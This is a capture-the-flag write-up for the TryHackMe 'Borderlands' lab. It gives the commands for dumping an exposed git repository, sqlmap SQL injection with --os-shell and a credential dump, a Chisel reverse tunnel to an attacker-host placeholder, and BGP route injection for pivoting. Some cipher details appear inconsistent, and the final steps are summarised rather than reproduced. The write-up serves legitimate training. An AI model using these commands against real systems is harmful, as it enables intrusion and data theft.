# 🌍 Borderlands - TryHackMe Write-up

> **Difficulty:** Beginner - Intermediate  
> **Platform:** TryHackMe  
> **Category:** Web Exploitation | Reverse Engineering | SQL Injection | Pivoting

---
![Uploading a.png…]()


# 📖 Lab Summary

Borderlands is a beginner-to-intermediate TryHackMe room that demonstrates how multiple vulnerabilities can be chained together to achieve full system compromise.

During this lab we will learn:

- Git Repository Enumeration
- Source Code Review
- APK Reverse Engineering
- Vigenère & Juniper Cipher Analysis
- SQL Injection
- SQLMap Exploitation
- Reverse Shell
- Internal Network Pivoting
- BGP Routing
- Packet Analysis

---

# 🎯 Attack Path

```
Recon
   │
   ▼
Nmap Scan
   │
   ▼
Exposed .git Repository
   │
   ▼
Source Code Review
   │
   ▼
APK Reverse Engineering
   │
   ▼
Recover API Key
   │
   ▼
SQL Injection
   │
   ▼
Database Dump
   │
   ▼
OS Shell
   │
   ▼
Reverse Shell
   │
   ▼
Internal Network Pivoting
   │
   ▼
BGP Configuration
   │
   ▼
Capture Final Flag
```

---

# 🔍 Phase 1 - Initial Enumeration

## 🎯 Objective

Identify all accessible services running on the target machine.

---

## Step 1 - Connect to VPN

Connect to the TryHackMe VPN and obtain the target IP address.

```bash
sudo openvpn <vpn-file.ovpn>
```

Target IP

```
10.48.xxx.xxx
```

---

## Step 2 - Port Scanning

Perform an initial Nmap scan.

```bash
nmap -sC -sV <TARGET-IP>
```

### Open Ports

| Port | Service |
|------|----------|
|22|SSH|
|80|HTTP|
|8080|HTTP|

During web enumeration an exposed Git repository was discovered.
<img width="753" height="381" alt="e" src="https://github.com/user-attachments/assets/0bf17e63-2024-4ffb-9218-d882b5a0fc1c" />


```
http://TARGET-IP/.git/
```

---

# 📂 Phase 2 - Git Repository Enumeration

## 📖 Understanding the .git Directory

Git is a version control system that stores the complete history of a project.

Important Git objects include:

- Blob → Stores file contents
- Tree → Represents directory structure
- Commit → Snapshot of the project
- HEAD → Points to the latest commit

If the `.git` directory is publicly accessible, attackers may recover the complete source code, deleted files, API keys, passwords, and historical commits.

---

## Dumping the Repository

Tool Used

- Git Dumper

Command

```bash
git-dumper http://TARGET-IP/.git ./git-data
```

Repository successfully downloaded.

---

## Recovering the First Flag

While reviewing the recovered source code, the following file contained the first flag.
<img width="1084" height="316" alt="d" src="https://github.com/user-attachments/assets/3bd9fe09-08cb-4be4-a43a-bfd6bfe5a07f" />


```
home.php
```

Flag

```
WEBLhv***
```

---

## Exploring Git Objects

Instead of reviewing only the extracted files, Git objects were explored manually.

Useful Commands

```bash
git cat-file -t <object>
```

```bash
git cat-file -p <object>
```

By exploring blobs, trees and commits, another hidden flag was recovered.

Git Flag

```
GITtF***
```

---

# 📱 Phase 3 - APK Reverse Engineering

## Objective

Analyze the Android application to recover hidden information.

---

## Tools Used

- JADX
- APKTool

---

## Decompile APK

### JADX

```bash
jadx mobile-app-prototype.apk
```

### APKTool

```bash
apktool d mobile-app-prototype.apk
```

Search for the encrypted API key.

```bash
grep -rn "encrypted_api_key"
```
<img width="1158" height="295" alt="c" src="https://github.com/user-attachments/assets/2724096b-bbad-4dfb-9ad6-88fb2dfeca4a" />

Recovered values

Encrypted

```
CBQOSTEFZNL5U8LJB2hhBTDvQi2zQo
```

Plaintext

```
ANDVOWLDLAS5Q8OQZ2tu
```

---

# 🔐 Phase 4 - Cipher Analysis

Several decoding techniques were attempted before identifying the encryption algorithm.

The encryption used:

- Vigenère Cipher
- Juniper Cipher
  
<img width="1143" height="590" alt="f" src="https://github.com/user-attachments/assets/298f4b57-8d7a-42ea-a3e3-668f251f2dee" />


Using the Vigenère table, the keyword was recovered.

```
CONTEXT
```

Repeating the key successfully revealed the hidden flag.

---

# 💉 Phase 5 - SQL Injection

## Finding the Injection Point

While reviewing the application source code, a hidden API endpoint was discovered.

```
api.php
```

Parameters

```
documentid
apikey
```

The endpoint was vulnerable to SQL Injection.
<img width="1084" height="316" alt="d" src="https://github.com/user-attachments/assets/3f3bc2c4-823c-4477-91b4-a2f2a34b111c" />


---

## Database Enumeration

Enumerate databases.

```bash
sqlmap -r req2.txt --dbs --batch
```

Enumerate tables.

```bash
sqlmap -r req2.txt -D myfirstwebsite --tables --batch
```

Dump user credentials.

```bash
sqlmap -r req2.txt -D myfirstwebsite -T users --dump --batch
```

Recovered

- Username
- Password Hash

Example

```
$2y$10$.........................
```

Recovered Password

```
potato
```

---

# 💻 Phase 6 - Operating System Shell

After confirming SQL Injection, SQLMap was used to obtain an operating system shell.

```bash
sqlmap -u "http://botherland.thm/api.php?documentid=1&apikey=<APIKEY>" --os-shell --batch
```
<img width="1093" height="253" alt="1" src="https://github.com/user-attachments/assets/fa98eb00-bba7-44d5-be00-ae560e38f16d" />


A PHP reverse shell was uploaded to establish a more stable connection.

<img width="1020" height="529" alt="2" src="https://github.com/user-attachments/assets/3e61784d-b7b3-4b49-8de5-6488ae7c95d1" />


---

## Stabilizing the Shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Advantages

- Interactive Bash
- Tab Completion
- Better Command History
- Improved Terminal Stability

User Flag

```
Webapp:48a5****************
```

---

# 🌐 Phase 7 - Internal Network Enumeration

## Enumerating Network Interfaces

```bash
ip addr
```

Discovered Networks

```
172.16.1.0/24
172.18.0.0/16
```

View routing table.

```bash
ip route
```

---

## Host Discovery

```bash
nmap -sn 172.16.1.0/24
```

Discovered Host
<img width="1045" height="371" alt="3" src="https://github.com/user-attachments/assets/fea11fb1-1ada-4fbd-a264-6b9db42b9b9a" />

```
172.16.1.128
```

---

# 🔀 Phase 8 - Network Pivoting

To access the internal network, Chisel was used to create a SOCKS tunnel.

Server

```bash
chisel server --reverse -p 8080
```

Client

```bash
chisel client <ATTACKER-IP>:8080 R:socks
```

Proxychains was configured to access internal services through the tunnel.

---

> **Note**
>
> While documenting this write-up, my Chisel tunnel experienced compatibility issues on the target system. I had already completed the room successfully several times, so the remaining steps are summarized instead of reproduced.

---

# 📡 Phase 9 - BGP Configuration

Router configuration.

```text
router1.ctx.ctf# config terminal
router bgp 60001
network 172.16.2.0/25
network 172.16.3.0/25
end
clear ip bgp *
```

---

# 📦 Phase 10 - Capturing Network Traffic

Capture packets.

```bash
tcpdump -i eth0 -A
```

Filter the flag.

```bash
tcpdump -i eth0 -A | grep FLAG:UDP
```

The final flag was recovered from the captured network traffic.

---

# 🛠️ Tools Used

- Nmap
- Git Dumper
- Git
- JADX
- APKTool
- SQLMap
- Burp Suite
- Chisel
- Proxychains
- Python
- tcpdump

---

# 📚 Skills Learned

- Web Enumeration
- Git Repository Exposure
- Git Object Analysis
- Android APK Reverse Engineering
- Vigenère Cipher Analysis
- Juniper Cipher
- SQL Injection
- SQLMap Automation
- Reverse Shell
- TTY Stabilization
- Internal Network Pivoting
- SOCKS Proxy Tunneling
- BGP Fundamentals
- Packet Capture Analysis

---

# 🏁 Conclusion

Borderlands is an excellent room for beginners looking to understand how multiple vulnerabilities can be chained together during a real-world penetration test.

The room demonstrates the importance of secure source code management, protecting API secrets, validating user input, and securing internal infrastructure. It also provides valuable hands-on experience with pivoting, routing, and packet analysis after initial compromise.

Overall, this room offers practical exposure to the complete penetration testing lifecycle—from reconnaissance and exploitation to post-exploitation and internal network enumeration.
